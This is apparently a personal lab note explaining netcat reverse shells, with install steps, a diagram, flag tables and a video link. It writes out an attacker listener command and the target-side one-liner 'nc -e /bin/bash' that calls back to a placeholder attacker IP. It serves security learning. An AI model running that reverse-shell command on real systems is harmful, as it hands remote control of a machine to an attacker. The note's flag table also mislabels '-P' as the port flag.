# 🔄 Reverse Shell — Netcat

> [!warning] A reverse shell is a connection where the target machine initiates a connection back to the listener.

## 🧠 How it works

Unlike a bind shell, the target connects to the attacker's machine.

```
┌──────────────────┐       ┌──────────────────┐
│  Attacker        │       │  Target          │
│                  │       │                  │
│  Netcat Listener │◄──────│  Netcat Client   │
│                  │       │                  │
│  Receives        │       │  Initiates       │
│  connection      │       │  connection      │
└──────────────────┘       └──────────────────┘
```

![[reverse-shell-vs-bind-shell-image.png|336]]
## 1. 📦 Installation

> [!important] First, update your package repositories and install `nc-traditional`.

```bash
sudo apt update
sudo apt install nc-traditional
```

## 2. ⚙️ Configuration

Configure Netcat to use the traditional version:

```bash
sudo update-alternatives --config nc
```

> [!warning] Select **traditional nc** from the available options.

## 3. 🖥️ Lab Architecture

Before testing connectivity, understand your lab architecture:

- **Attacker machine:** Testing machine.
- **Machine B:** Remote test machine.
- **Network:** Ensure both machines can communicate.
- **Firewall:** Check that the required traffic is permitted.

## 4. 🔌 Connectivity Testing

> [!important] We use Netcat to initialize reverse shell connectivity between two machines.

**Attacker machine — Listening:**

```bash
nc -lvnP <PORT> -s <attacker IP address>
```

> [!example] Flags explanation

| Flag | Description |
| ---- | ----------- |
| `-l` | listening   |
| `-v` | verbose     |
| `-n` | IP only     |
| `-P` | port        |

**Machine B — Connecting:**

```bash
nc -e /bin/bash <attacker IP address> <port> 
```

> [!example] Flags explanation

| Flag | Description  |
| ---- | ------------ |
| `-e` | shell expose |

> [!success] If the connection is successful, you should be able to access machine B.

## 🎥 Video Reference

![](https://www.youtube.com/watch?v=bXCeFPNWjsM)
